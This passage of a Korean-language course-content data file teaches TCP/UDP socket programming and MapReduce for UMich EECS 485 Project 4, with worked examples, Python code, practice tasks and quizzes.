          'ACK·재전송·시퀀스 번호로 유실 없음 & 순서 보장',
          '보장 없음 (유실·중복·역전 가능)',
        ],
        [
          '데이터 경계',
          '바이트 스트림 (프레이밍 직접 구현 필요)',
          '메시지(데이터그램) 경계 보존',
        ],
        [
          '헤더 크기 & 오버헤드',
          '최소 20바이트 + 흐름/혼잡 제어 오버헤드',
          '8바이트 고정, 초저지연·경량',
        ],
        [
          'EECS 485 P4 용도',
          '워커 등록, Map/Reduce 작업 할당, 완료 보고, shutdown 명령',
          '워커 → 매니저 2초 주기 하트비트(Heartbeat) 전송',
        ],
      ],
    },
    workedExamples: [
      {
        title: '예제 1: TCP 바이트 스트림 분할 수신과 루프 기반 완전 수신 트레이스',
        problem:
          '워커가 매니저에게 120바이트 크기의 JSON 등록 메시지 {"message_type": "register", "worker_host": "localhost", "worker_port": 6001} 를 TCP로 전송하고 연결을 닫았다. 네트워크 혼잡으로 첫 recv(4096)는 앞 40바이트만, 두 번째 recv(4096)는 나머지 80바이트를, 세 번째 recv(4096)는 b""를 반환했다. 잘못된 단일 recv 코드와 올바른 루프 수신 코드의 동작을 단계별로 추적하라.',
        steps: [
          '1단계 (잘못된 구현): data = clientsocket.recv(4096); msg = json.loads(data.decode("utf-8")) 를 실행하면 첫 recv()가 40바이트(\'{"message_type": "register", "worker_hos\')만 반환한다.',
          '2단계 (JSON 파싱 크래시): 잘린 문자열을 json.loads()에 넘기면 json.JSONDecodeError(Unterminated string)가 발생하며 워커 등록이 실패한다.',
          '3단계 (올바른 루프 수신 초기화): message_chunks = [] 리스트를 만들고 while True: data = clientsocket.recv(4096) 루프를 진입한다.',
          '4단계 (청크 누적): 1회차에 40바이트를 append, 2회차에 80바이트를 append한다. 3회차에 송신측이 close()하며 보낸 TCP FIN을 만나 recv()가 빈 바이트 b""를 반환하므로 if not data: break로 루프를 탈출한다.',
          '5단계 (재조립 및 파싱): b"".join(message_chunks).decode("utf-8") 로 완전한 120바이트 문자열을 복원한 뒤 json.loads()를 호출해 정상 딕셔너리를 얻는다.',
        ],
        answer:
          'TCP는 메시지 경계를 보장하지 않으므로 단일 recv()에 의존하면 큰 메시지나 혼잡 구간에서 JSONDecodeError가 발생한다. 송신측 close(EOF)까지 루프로 청크를 누적하거나 길이 접두사/구분자 프레이밍을 사용해야 안전하다.',
      },
      {
        title: '예제 2: 멀티스레드 UDP 하트비트 감시와 워커 장애 판정 타임라인',
        problem:
          'EECS 485 P4에서 워커 W1은 2초마다 UDP 하트비트를 보내고, 매니저의 Fault Monitor 스레드는 1초마다 모든 워커를 검사해 (현재시각 - last_heartbeat > 10초)이면 dead로 판정한다. W1이 t=0, 2, 4초에 하트비트를 보낸 뒤 t=5초에 SIGKILL로 죽었다. 매니저의 상태 변화를 시간순으로 추적하고, 만약 매니저가 t=7초에 W1에게 새 TCP 작업을 보내려 했다면 어떻게 되는지 분석하라.',
        steps: [
          '1단계 (t=0, 2, 4초): 매니저의 UDP 스레드가 W1의 하트비트를 받을 때마다 lock을 잡고 workers[W1]["last_heartbeat"] = time.time() 을 갱신한다. t=4초 기준 last_heartbeat = 4.0.',
          '2단계 (t=5초 — 크래시 발생): W1이 강제 종료되어 더 이상 하트비트를 보내지 못한다. 그러나 매니저의 타임아웃(10초)이 아직 안 지났으므로 t=6초 검사에서 (6 - 4 = 2 <= 10) 여전히 alive로 보인다.',
          '3단계 (t=7초 — 조기 감지 상황): 만약 매니저가 t=7초에 W1의 TCP 포트로 작업 할당 메시지를 sendall()하려 하면, W1 프로세스가 이미 죽어 OS 커널이 RST 패킷을 돌려보내므로 즉시 ConnectionRefusedError가 발생한다. 잘 설계된 매니저는 이 예외를 잡아 10초를 기다리지 않고 즉시 W1을 dead 처리하고 작업을 재큐잉한다.',
          '4단계 (t=14초 vs t=15초 — 하트비트 타임아웃): t=7초에 TCP 전송이 없었다고 가정하면, t=14초 검사에서는 (14 - 4 = 10, 아직 > 10 불충족), t=15초 검사에서 (15 - 4 = 11 > 10) 조건이 참이 된다.',
          '5단계 (장애 복구): 매니저는 W1의 state를 "dead"로 변경하고, W1에 할당되어 있던 미완료 Map/Reduce 태스크를 pending 큐로 되돌려 다른 ready 워커에게 재할당한다.',
        ],
        answer:
          'UDP 하트비트 감시는 최대 10~11초 내에 무응답 워커를 탐지하며, 작업 전송 시 발생하는 ConnectionRefusedError까지 함께 처리하면 훨씬 빠르게 장애를 감지하고 태스크를 재할당할 수 있다.',
      },
    ],
    codeExample: {
      title: 'EECS 485 P4 스타일: TCP 완전 수신 서버 + UDP 하트비트 감시 멀티스레드 패턴 (Python)',
      language: 'python',
      code: `import json
import socket
import threading
import time

class SimpleManager:
    def __init__(self, host: str, port: int):
        self.host = host
        self.port = port
        self.shutdown = False
        self.lock = threading.Lock()
        self.last_heartbeat: dict[tuple[str, int], float] = {}

    def udp_heartbeat_listener(self):
        """UDP 소켓으로 워커 하트비트를 수신하는 백그라운드 스레드."""
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind((self.host, self.port))
            sock.settimeout(1.0)
            while not self.shutdown:
                try:
                    raw, _ = sock.recvfrom(4096)
                except socket.timeout:
                    continue
                msg = json.loads(raw.decode("utf-8"))
                if msg.get("message_type") == "heartbeat":
                    worker_id = (msg["worker_host"], msg["worker_port"])
                    with self.lock:
                        self.last_heartbeat[worker_id] = time.time()

    def tcp_server_loop(self):
        """TCP 소켓으로 JSON 메시지를 끝(EOF)까지 안전하게 수신."""
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind((self.host, self.port))
            sock.listen()
            sock.settimeout(1.0)
            while not self.shutdown:
                try:
                    conn, _ = sock.accept()
                except socket.timeout:
                    continue
                with conn:
                    conn.settimeout(1.0)
                    chunks = []
                    while True:
                        try:
                            data = conn.recv(4096)
                        except socket.timeout:
                            continue
                        if not data:
                            break
                        chunks.append(data)
                    msg = json.loads(b"".join(chunks).decode("utf-8"))
                    if msg.get("message_type") == "shutdown":
                        self.shutdown = True`,
      walkthrough: [
        'TCP(SOCK_STREAM)와 UDP(SOCK_DGRAM)는 서로 다른 프로토콜 포트 공간이므로 같은 (host, port) 번호에 동시에 bind()할 수 있습니다 — EECS 485 P4 매니저의 핵심 설계입니다.',
        '두 소켓 모두 setsockopt(SO_REUSEADDR, 1)과 settimeout(1.0)을 설정하여 포트 재바인딩 오류를 막고, shutdown 플래그가 True가 되면 최대 1초 안에 블로킹을 탈출하도록 만듭니다.',
        'UDP 스레드는 self.last_heartbeat 딕셔너리를 갱신할 때 with self.lock: 으로 감싸 메인 스레드의 장애 감시 순회와 충돌(Race Condition)하지 않게 보호합니다.',
        'TCP 서버는 단일 recv() 대신 b""(EOF)가 올 때까지 chunks 리스트에 모은 뒤 b"".join(chunks)로 결합해 TCP 바이트 스트림 분할 문제를 해결합니다.',
        'shutdown 메시지를 받으면 self.shutdown = True를 설정하고, 메인 스레드에서 udp_thread.join()을 호출해 모든 스레드가 깔끔하게 종료된 뒤 프로세스를 마칩니다.',
      ],
    },
    pitfalls: [
      'TCP와 UDP가 같은 포트 번호를 공유할 수 없다고 착각하는 실수: OS 커널은 (프로토콜, IP, 포트)로 소켓을 구분하므로 매니저가 TCP 6000과 UDP 6000을 동시에 bind하는 것은 완전히 합법적이며 P4 스펙 요구사항입니다.',
      'socket.settimeout(1) 없이 accept()/recvfrom()을 호출하는 실수: shutdown 신호가 들어와도 다른 스레드가 블로킹 소켓에 영원히 갇혀 join()에서 데드락이 걸리고 오토그레이더가 타임아웃됩니다.',
      'while not done: pass 같은 Busy Waiting 루프를 스레드에 넣는 실수: CPU 코어를 100% 점유하고 GIL 경합을 일으켜 다른 스레드의 소켓 처리가 극도로 느려집니다. 반드시 time.sleep(0.1)이나 Event.wait()를 쓰세요.',
      'TCP에서 recv(4096) 한 번으로 전체 JSON이 온다고 가정하는 실수: 작은 테스트에서는 우연히 통과하지만, 파일 경로 리스트가 긴 큰 메시지에서 절반만 읽혀 JSONDecodeError가 터집니다.',
    ],
    practiceTask:
      '멀티스레드 TCP 서버에서 하나의 연결을 끊지 않고(Persistent Connection) 여러 개의 JSON 메시지를 연속으로 주고받으려고 합니다. EOF 기반(close까지 읽기) 방식은 연결을 끊어야 하므로 쓸 수 없습니다. (1) 4바이트 빅엔디안 길이 접두사(Length-Prefixed Framing)로 메시지를 송신하는 send_msg(sock, obj)와 (2) 정확히 N바이트를 다 읽을 때까지 루프하는 recv_exact(sock, n) 및 recv_msg(sock) 함수를 파이썬으로 작성해 보세요.',
    practiceHint:
      'struct.pack("!I", len(payload))로 4바이트 부호 없는 빅엔디안 정수를 앞에 붙이고, 수신측에서는 먼저 recv_exact(sock, 4)로 길이를 unpack한 뒤 다시 recv_exact(sock, length)로 본문을 정확히 읽어오면 됩니다.',
    practiceSolution:
      'import json, struct\n\ndef send_msg(sock, obj):\n    payload = json.dumps(obj).encode("utf-8")\n    header = struct.pack("!I", len(payload))\n    sock.sendall(header + payload)\n\ndef recv_exact(sock, n):\n    buf = bytearray()\n    while len(buf) < n:\n        chunk = sock.recv(n - len(buf))\n        if not chunk:\n            raise EOFError("Connection closed prematurely")\n        buf.extend(chunk)\n    return bytes(buf)\n\ndef recv_msg(sock):\n    (length,) = struct.unpack("!I", recv_exact(sock, 4))\n    return json.loads(recv_exact(sock, length).decode("utf-8"))',
    quizzes: [
      {
        question: 'TCP 소켓 프로그래밍에서 송신측이 sendall(10000_bytes)을 1번 호출했을 때, 수신측의 recv(4096) 동작에 대한 설명으로 가장 정확한 것은?',
        options: [
          '무조건 정확히 4096바이트를 반환하고 나머지는 버린다',
          '최소 1바이트에서 최대 4096바이트 사이의 임의 크기 데이터를 반환할 수 있으며, 전체를 받으려면 루프로 반복 호출해야 한다',
          'TCP가 자동으로 10000바이트를 모두 모아 한 번에 반환한다',
          '메시지 크기가 버퍼를 초과하므로 즉시 ConnectionResetError를 발생시킨다',
        ],
        answerIndex: 1,
        explanation:
          'TCP는 메시지 경계가 없는 바이트 스트림이며, recv(bufsize)는 현재 커널 수신 버퍼에 도착해 있는 데이터를 최대 bufsize만큼 반환합니다(심지어 4096보다 적을 수도 있음). 따라서 프레이밍 규칙에 따라 루프로 누적 수신해야 합니다.',
      },
      {
        question: 'EECS 485 P4에서 워커의 생사 확인(Heartbeat) 전송 프로토콜로 TCP 대신 UDP를 사용하는 가장 타당한 이유는?',
        options: [
          'UDP가 TCP보다 데이터 보안을 더 강력하게 암호화하기 때문',
          'UDP는 3-Way Handshake와 연결 상태 유지 비용이 없는 경량 프로토콜이며, 간헐적 패킷 1~2개 유실은 다음 주기 하트비트로 자연스럽게 복구되기 때문',
          '파이썬 threading 모듈에서는 TCP 소켓을 백그라운드 스레드에서 쓸 수 없기 때문',
          'UDP는 패킷 순서와 무손실 전달을 하드웨어 차원에서 보장하기 때문',
        ],
        answerIndex: 1,
        explanation:
          '2초마다 수십~수천 대의 워커가 보내는 하트비트에 매번 TCP 연결을 맺고 끊는 것은 오버헤드가 크며, 10초 타임아웃 창 안에서는 UDP 패킷 1~2개가 유실되어도 다음 하트비트가 도착하면 문제없습니다.',
      },
      {
        question: '파이썬(CPython)의 GIL(Global Interpreter Lock)이 존재함에도 불구하고 네트워크 소켓 서버에서 threading이 효과적인 이유는?',
        options: [
          'threading 모듈을 쓰면 GIL이 완전히 비활성화되기 때문',
          '소켓 I/O 대기나 sleep() 동안 CPython이 GIL을 해제하여 다른 스레드가 실행될 수 있기 때문',
          'OS 커널이 파이썬 스레드를 자동으로 별도 프로세스로 복제해 주기 때문',
          '네트워크 서버는 메모리 공유가 전혀 필요 없기 때문',
        ],
        answerIndex: 1,
        explanation:
          'GIL은 CPU 바운드 파이썬 바이트코드 실행의 병렬화를 막지만, 블로킹 I/O(소켓 recv/accept, 디스크 읽기, sleep) 시점에는 GIL을 놓아주므로 I/O 바운드 동시성 처리에는 스레드가 잘 작동합니다.',
      },
      {
        question: '서버 소켓에 sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)을 설정하는 주된 목적은?',
        options: [
          '여러 프로세스가 동시에 같은 TCP 패킷을 복사해서 받기 위해',
          '직전에 종료된 서버 소켓이 TIME_WAIT 상태에 남아 있더라도 같은 포트에 즉시 다시 bind()할 수 있게 하기 위해',
          'recv() 호출 시 타임아웃을 1초로 고정하기 위해',
          'TCP 혼잡 제어 알고리즘을 끄고 최대 속도로 전송하기 위해',
        ],
        answerIndex: 1,
        explanation:
          'TCP 연결 종료 후 TIME_WAIT 상태가 남아 있는 포트는 기본적으로 재바인딩 시 EADDRINUSE 오류가 납니다. SO_REUSEADDR를 켜면 서버를 즉시 재시작할 수 있습니다.',
      },
    ],
    resources: [
      {
        label: 'Python 공식 문서 — socket 저수준 네트워킹 인터페이스 (한국어)',
        url: 'https://docs.python.org/ko/3/library/socket.html',
        type: 'doc',
      },
      {
        label: 'Python 공식 문서 — threading 스레드 기반 병렬성 (한국어)',
        url: 'https://docs.python.org/ko/3/library/threading.html',
        type: 'doc',
      },
      {
        label: 'UMich EECS 485 공식 코스 웹사이트 (P4 MapReduce)',
        url: 'https://eecs485.org/',
        type: 'doc',
      },
    ],
  },

  'um-485-4': {
    summary:
      '단일 머신의 RAM과 디스크로 처리할 수 없는 테라바이트~페타바이트 규모의 데이터를 수백~수천 대의 범용(Commodity) 서버에 분산 처리하기 위해 구글이 발표한 프로그래밍 모델이 MapReduce입니다. 개발자는 분산 스케줄링, 네트워크 전송, 장애 복구를 신경 쓰지 않고 오직 Map(데이터 변환·필터링)과 Reduce(같은 키 기준 집계) 두 함수만 작성하면 됩니다. UMich EECS 485 P4에서는 이 분산 실행 엔진(Manager + 다수의 Worker)을 직접 밑바닥부터 구현하며, 해시 파티셔닝, 외부 병합 정렬(heapq.merge 스트리밍), Barrier 동기화, 그리고 워커 크래시 시 장애 복구 메커니즘을 완벽히 체득합니다.',
    sections: [
      {
        heading: '1. MapReduce 패러다임과 4단계 데이터 파이프라인',
        body: [
          'MapReduce의 핵심 철학은 "데이터를 계산 노드로 옮기는 대신, 계산(코드)을 데이터가 있는 곳으로 보내고(Data Locality), 순차적인 큰 배치 처리로 처리량(Throughput)을 극대화한다"는 것입니다. 전체 파이프라인은 크게 ① Input Partitioning(입력 분할), ② Map 단계, ③ Shuffle & Sort(Group) 단계, ④ Reduce 단계의 4단계로 흐릅니다. 모든 중간 데이터는 텍스트 기반의 key\\tvalue 스트림으로 표준화됩니다.',
          'Map 단계에서는 각 입력 파티션(파일 묶음)을 맡은 Mapper가 사용자 정의 map 실행 파일에 입력을 stdin으로 흘려보내고, stdout으로 쏟아지는 (key, value) 쌍들을 받아 해시 파티셔닝(Hash Partitioning)합니다. 구체적으로 R개의 리듀서가 있을 때, 각 키는 partition = int(hashlib.md5(key.encode("utf-8")).hexdigest(), 16) % R 공식으로 0부터 R-1까지의 버킷 파일에 기록됩니다. 여기서 핵심 불변식(Invariant)은 "동일한 key는 어느 Mapper에서 나왔든 반드시 정확히 같은 Reduce 파티션으로 모여야 한다"는 점입니다.',
          'Shuffle & Sort(EECS 485 P4에서는 Map 끝단의 파티션별 정렬 + Reduce 시작단의 다중 파일 병합)는 MapReduce에서 가장 중요한 다리입니다. 각 Mapper가 자신의 파티션 출력 파일을 키 기준으로 정렬(Sort)해 두면, Reduce 태스크는 M개의 Mapper가 생성한 해당 파티션 파일들을 입력으로 받아 k-way 외부 병합(heapq.merge)을 수행합니다. 이렇게 하면 모든 (key, value) 쌍이 키별로 완벽히 인접하게 모여 Reduce 실행 파일의 stdin으로 스트리밍되고, Reducer는 현재 키가 바뀔 때만 집계 결과를 출력하면 되므로 O(1)에 가까운 메모리로 초대용량 데이터를 집계할 수 있습니다.',
        ],
        bullets: [
          'Map 시그니처: (doc_id, content) → list of (intermediate_key, intermediate_value) (예: 단어 빈도수 → ("michigan", "1"))',
          'Partitioning 불변식: hash(k) % num_reducers 는 결정적(Deterministic)이어야 함 — 파이썬 내장 hash()는 프로세스마다 PYTHONHASHSEED가 달라지므로 절대 금지! 반드시 MD5 같은 고정 해시 사용',
          'Global Barrier(전역 장벽): 단 하나의 Map 태스크라도 끝나지 않으면 특정 키의 일부 값이 아직 누락된 상태이므로, 모든 Map 태스크가 완료될 때까지 어떤 Reduce 태스크도 시작할 수 없음',
          'Combiner(선택적 최적화): Mapper 출력 직후 로컬에서 미니 Reduce를 수행해 네트워크로 이동할 중간 데이터 크기를 줄임 — 단, 연산이 결합법칙·교환법칙(예: 합계, 최댓값)을 만족할 때만 안전 (평균 mean은 바로 적용 불가!)',
        ],
      },
      {
        heading: '2. EECS 485 P4 아키텍처: Manager-Worker 통신과 작업 분배',
        body: [
          'EECS 485 P4는 단일 Manager 프로세스와 여러 Worker 프로세스로 구성된 마스터-워커(Master-Worker) 아키텍처입니다. 워커가 기동하면 먼저 매니저에게 TCP로 register 메시지를 보내 자신의 (host, port)를 알리고, 매니저로부터 register_ack를 받으면 즉시 별도 스레드에서 2초 간격으로 UDP heartbeat를 송신하기 시작합니다. 매니저는 각 워커의 상태를 ready(대기 중), busy(태스크 수행 중), dead(응답 없음) 3가지로 관리합니다.',
          '클라이언트가 new_manager_job 메시지를 보내면 매니저는 작업을 FIFO 큐에 넣고 순차적으로 처리합니다. 작업 시작 시 매니저는 입력 디렉터리의 파일들을 정렬한 뒤 Round-Robin 방식으로 num_mappers개의 Map 태스크로 분할합니다. 이어서 공유 임시 디렉터리(prefix="mapreduce-shared-")를 생성하고, ready 상태인 워커에게 new_map_task 메시지를 TCP로 전송합니다. 워커는 map 실행기를 subprocess로 돌리고 파티션별 정렬 결과를 로컬 임시 디렉터리에 만든 뒤, 완료 시점에 공유 디렉터리로 원자적으로 이동(shutil.move)하고 매니저에게 finished를 보고합니다.',
          '모든 Map 태스크가 finished되면 매니저는 비로소 num_reducers개의 Reduce 태스크를 생성해 워커들에게 분배합니다. 각 Reduce 워커는 공유 디렉터리에서 자신의 파티션 번호에 해당하는 모든 맵 출력 파일(map*-part0000k)을 모아 메모리 폭주 없이 heapq.merge로 스트리밍 병합하며 reduce 실행기에 파이프 연결합니다. 최종 출력(part-00000 ~ part-0000{R-1})이 목적지 디렉터리에 모두 저장되면 하나의 MapReduce Job이 완료됩니다.',
        ],
        bullets: [
          '입력 파일 라운드 로빈 분할: 파일 리스트를 정렬 후 task_id = idx % num_mappers 로 배정해 매퍼 간 입력 파일 수 균형 유지',
          '원자적 파일 이동: 워커가 로컬 임시 디렉터리에서 쓰기·정렬을 끝낸 뒤 공유 디렉터리로 이동(move)해야, 워커가 중간에 죽었을 때 반쯤 쓰인 오염된(Partial) 파일이 남지 않음',
          '메모리 효율(Streaming): heapq.merge(*open_files)는 각 파일에서 현재 줄 1개씩만 힙에 유지하므로, 입력 크기가 수십 GB여도 RAM 사용량이 O(M)으로 고정됨',
          'EECS 485 P4 종료 프로토콜: 매니저가 shutdown을 받으면 살아 있는 모든 워커에게 TCP shutdown을 전파한 뒤, 자신의 스레드들을 join()하고 종료',
        ],
      },
      {
        heading: '3. 장애 복구(Fault Tolerance), Straggler와 결정성 요구조건',
        body: [
          '분산 시스템에서 하드웨어 고장이나 프로세스 크래시는 예외가 아니라 일상입니다. MapReduce가 수천 대의 값싼 서버에서 안정적으로 돌아가는 비결은 "워커는 무상태(Stateless)에 가깝고, 모든 태스크는 재실행 가능하다"는 설계에 있습니다. 워커가 Map 또는 Reduce 도중 죽으면 매니저는 UDP 하트비트 타임아웃(10초 초과)이나 TCP ConnectionRefusedError로 이를 감지합니다.',
          '워커가 dead로 판정되면 매니저는 해당 워커가 현재 수행 중이던(busy였던) 미완료 태스크를 다시 미할당 큐에 넣고 다른 ready 워커에게 즉시 재할당합니다. 이때 중요한 점은, EECS 485 P4처럼 완료된 Map 출력을 공유 파일시스템(GFS/NFS/공유 디스크)에 저장하는 구조에서는 이미 끝난 Map 태스크를 다시 돌릴 필요가 없지만, 원래 구글 논문(Map 출력이 워커의 로컬 디스크에 저장됨)에서는 워커가 죽으면 그 워커가 "과거에 이미 완료했던 Map 태스크"까지도 출력 파일이 소실되었으므로 모두 재실행해야 합니다!',
          '또 다른 실전 병목은 Straggler(느림보 노드)입니다. 100개의 태스크 중 99개는 1분 만에 끝났는데 디스크가 낡은 1개 노드가 30분째 버티면 전체 작업이 지연됩니다. 구글 MapReduce는 작업 막바지에 아직 안 끝난 소수의 태스크를 다른 유휴 워커에 중복 실행(Backup Tasks / Speculative Execution)하고 먼저 끝나는 결과를 채택합니다. 단, 재실행이나 중복 실행이 데이터 중복/오염을 만들지 않으려면 Map과 Reduce 함수가 결정적(Deterministic)이고 부수 효과가 없어야 하며, 출력 커밋이 원자적(Atomic Rename)이어야 합니다.',
        ],
        bullets: [
          'Worker 장애(P4 공유 디렉터리): 실행 중이던 미완료 태스크만 재할당 / 원 논문(로컬 디스크): 해당 워커가 완료했던 Map 태스크도 출력 접근 불가로 재실행 필요',
          'Manager(Master) 장애: 단일 장애점(SPOF, Single Point of Failure) — 원 논문에서는 주기적 체크포인트 저장 후 마스터 재시작 또는 전체 Job 재실행으로 대응',
          'Speculative Execution(Backup Tasks): Straggler로 인한 Tail Latency를 줄이기 위해 남은 태스크를 유휴 노드에 복제 실행, 먼저 완료된 출력만 채택',
          'Data Skew(키 쏠림): 특정 인기 키(예: "the", 유명 인플루언서 ID)에 전체 데이터의 90%가 몰리면 해당 키를 맡은 단 하나의 Reducer가 병목 → 2단계 Salting(키에 랜덤 접미사 분산 후 2차 집계)으로 해결',
        ],
      },
    ],
    comparisonTable: {
      title: 'MapReduce 파이프라인 4단계 핵심 비교',
      headers: ['단계', '입력', '핵심 연산', '출력', '메모리/병목 포인트'],
      rows: [
        [
          '1. Input Split',
          '원본 입력 파일 집합',
          '정렬 후 Round-Robin으로 M개 파티션 배정',
          'M개의 Map 태스크 정의',
          '파일 크기 편차가 크면 특정 매퍼가 느려짐(Straggler)',
        ],
        [
          '2. Map + Partition',
          '각 태스크의 원본 파일들',
          'map 실행기(stdin→stdout) + md5(key)%R 분배 + 파티션별 정렬',
          'M × R 개의 정렬된 중간 파일',
          '로컬 임시 파일에 쓰고 완료 시 공유 디렉터리로 원자적 이동',
        ],
        [
          '3. Shuffle & Merge',
          '특정 파티션 r의 M개 정렬 파일',
          'k-way 외부 병합 정렬 (heapq.merge)',
          '키별로 정렬된 단일 스트림',
          '파일 전체를 RAM에 올리지 말고 제너레이터로 스트리밍(O(M) 메모리)',
        ],
        [
          '4. Reduce',
          '키별로 정렬·그룹화된 스트림',
          'reduce 실행기(itertools.groupby 패턴)로 키별 집계',
          'R개의 최종 결과 파일 (part-00000..)',
          '특정 키에 데이터가 집중되는 Data Skew 시 단일 리듀서 병목',
        ],
      ],
    },
    workedExamples: [
      {
        title: '예제 1: Word Count 전체 MapReduce 파이프라인 추적 (M=2, R=2)',
        problem:
          '두 개의 입력 파일 file0="cat dog cat", file1="dog bird" 에 대해 M=2 매퍼, R=2 리듀서로 Word Count를 수행한다. 파티션 함수는 hash(k) % 2 로 가정하고, hash("cat")%2 = 0, hash("dog")%2 = 1, hash("bird")%2 = 0 이라고 할 때 Map → Partition & Sort → Merge → Reduce 전 단계의 파일 내용을 추적하라.',
        steps: [
          '1단계 (Map 실행): Mapper 0은 file0을 읽어 ("cat","1"), ("dog","1"), ("cat","1")을 출력한다. Mapper 1은 file1을 읽어 ("dog","1"), ("bird","1")을 출력한다.',
          '2단계 (Hash Partitioning & Local Sort): 각 매퍼가 키 해시에 따라 R=2개 버킷으로 나누고 알파벳순 정렬한다. Mapper 0 → part0: [("cat","1"), ("cat","1")], part1: [("dog","1")]. Mapper 1 → part0: [("bird","1")], part1: [("dog","1")].',
          '3단계 (Global Barrier 확인): 매니저는 Mapper 0과 Mapper 1이 모두 finished를 보고할 때까지 대기한다. 둘 다 끝나면 Reduce 태스크 0과 1을 스케줄링한다.',
          '4단계 (k-way Merge): Reducer 0은 (M0-part0, M1-part0)을 heapq.merge로 병합해 [("bird","1"), ("cat","1"), ("cat","1")] 스트림을 얻는다. Reducer 1은 (M0-part1, M1-part1)을 병합해 [("dog","1"), ("dog","1")] 스트림을 얻는다.',
          '5단계 (Reduce 집계 및 최종 출력): 각 리듀서가 itertools.groupby로 같은 키끼리 합산하여 최종 파일을 출력한다 → part-00000: "bird\\t1", "cat\\t2" / part-00001: "dog\\t2".',
        ],
        answer:
          '최종 출력은 2개의 파티션 파일로 생성된다: part-00000에는 bird(1), cat(2)가, part-00001에는 dog(2)가 키 정렬 상태로 정확히 집계된다.',
      },
      {
        title: '예제 2: 워커 크래시 발생 시 EECS 485 P4 장애 복구 및 재할당 트레이스',
        problem:
          '워커 W1, W2, W3이 등록된 상태에서 Map 태스크 3개(M0, M1, M2)와 Reduce 태스크 2개(R0, R1)가 실행된다. t=0에 W1←M0, W2←M1, W3←M2가 배정되었다. t=3에 W1이 M0을 완료했고, t=4에 W2가 크래시했으며, t=6에 W3이 M2를 완료했다. 매니저의 상태 전이와 Job 완료 과정을 추적하라.',
        steps: [
          '1단계 (t=0, 초기 분배): W1(busy, M0), W2(busy, M1), W3(busy, M2). pending_tasks = [].',
          '2단계 (t=3, M0 완료): W1이 공유 디렉터리에 M0의 파티션 파일들을 이동하고 finished 보고 → W1 상태는 ready로 전환, 완료 맵 카운트 = 1/3.',
          '3단계 (t=4~6, W2 크래시 및 M2 완료): W2는 t=4에 죽어 하트비트가 끊긴다. t=6에 W3이 M2를 완료해 ready 전환(완료 맵 = 2/3). 아직 M1이 미완료이므로 Barrier 때문에 Reduce 단계로 넘어가지 못한다.',
          '4단계 (t=14, 하트비트 타임아웃 감지): 마지막 하트비트로부터 10초 초과로 매니저가 W2를 dead로 변경한다. W2가 맡고 있던 미완료 태스크 M1을 pending_tasks에 복구한다.',
          '5단계 (재할당 및 Reduce 진행): ready 상태인 W1에게 M1을 재할당한다. W1이 M1을 완료(3/3)하면 Barrier가 풀리고, 살아 있는 W1과 W3에게 각각 R0와 R1을 할당해 Job을 정상 완료한다.',
        ],
        answer:
          'W2가 크래시하더라도 매니저가 하트비트 타임아웃으로 M1을 재큐잉해 유휴 워커(W1)에게 재할당하며, M1까지 모두 완료된 뒤에야 Reduce Barrier가 열리므로 최종 결과의 정확성이 완벽히 보존된다.',
      },
    ],
    codeExample: {
      title: 'EECS 485 P4 핵심: MD5 파티셔닝과 heapq.merge + groupby 스트리밍 Reduce (Python)',
      language: 'python',
      code: `import contextlib
import hashlib
import heapq
import itertools
import pathlib
import subprocess

def partition_index(key: str, num_reducers: int) -> int:
    """프로세스 간 결정적(Deterministic) 파티션 번호 계산 (내장 hash() 금지!)."""
    hexdigest = hashlib.md5(key.encode("utf-8")).hexdigest()
    return int(hexdigest, 16) % num_reducers

def run_streaming_reduce(
    input_paths: list[pathlib.Path],
    executable: pathlib.Path,
    output_path: pathlib.Path,
) -> None:
    """M개의 정렬된 파티션 파일을 O(M) 메모리로 외부 병합하며 Reduce 실행기에 스트리밍."""
    with contextlib.ExitStack() as stack:
        open_files = [
            stack.enter_context(path.open("r", encoding="utf-8"))
            for path in input_paths
        ]
        merged_stream = heapq.merge(*open_files)
        with output_path.open("w", encoding="utf-8") as outfile:
            with subprocess.Popen(
                [str(executable)],
                stdin=subprocess.PIPE,
                stdout=outfile,
                text=True,
            ) as proc:
                assert proc.stdin is not None
                for line in merged_stream:
                    proc.stdin.write(line)
                proc.stdin.close()
                if proc.wait() != 0:
                    raise RuntimeError(f"Reducer failed with code {proc.returncode}")

def wordcount_reducer(stdin_lines):
    """표준 입력이 키로 정렬되어 있다는 MapReduce 불변식을 활용한 O(1) 메모리 리듀서."""
    for key, group in itertools.groupby(stdin_lines, key=lambda s: s.partition("\\t")[0]):
        total = sum(int(line.partition("\\t")[2]) for line in group)
        print(f"{key}\\t{total}")`,
      walkthrough: [
        'partition_index()는 파이썬 프로세스마다 무작위 시드가 적용되는 내장 hash() 대신 hashlib.md5를 사용해 모든 매퍼 워커가 같은 키를 동일한 리듀서로 보내도록 보장합니다.',
        'contextlib.ExitStack()을 사용하면 입력 파일 개수 M이 동적으로 변하더라도 모든 파일 핸들이 예외 여부와 관계없이 안전하게 닫힙니다.',
        'heapq.merge(*open_files)는 이미 정렬된 M개의 파일 이터레이터를 최소 힙으로 병합해 한 번에 한 줄씩만 메모리로 끌어오는 지연(Lazy) 제너레이터입니다.',
        'subprocess.Popen으로 reduce 실행기의 stdin에 정렬된 줄을 곧바로 흘려보내고(Streaming), 쓰기가 끝나면 proc.stdin.close()로 EOF를 알려 데드락을 방지합니다.',
        'wordcount_reducer()는 전체 딕셔너리를 RAM에 쌓지 않고 itertools.groupby()로 연속된 동일 키 그룹만 즉석 합산하므로 키 개수가 수억 개여도 O(1) 메모리로 동작합니다.',
      ],
    },
    pitfalls: [
      '파티셔닝에 파이썬 내장 hash(key) % num_reducers를 쓰는 치명적 실수: Python 3는 HashDoS 방어를 위해 프로세스 시작마다 랜덤 시드를 적용하므로 워커 A와 워커 B가 같은 단어 "michigan"을 서로 다른 리듀서로 보내 결과가 쪼개집니다. 반드시 hashlib.md5를 쓰세요.',
      'Reduce 단계에서 모든 입력 파일을 list로 통째로 읽어 .sort()하는 실수: 작은 테스트에서는 통과하지만 대용량 데이터에서 OOM(Out of Memory)이 터지며 EECS 485 P4 스트리밍 요구사항 감점 대상입니다. 반드시 heapq.merge를 쓰세요.',
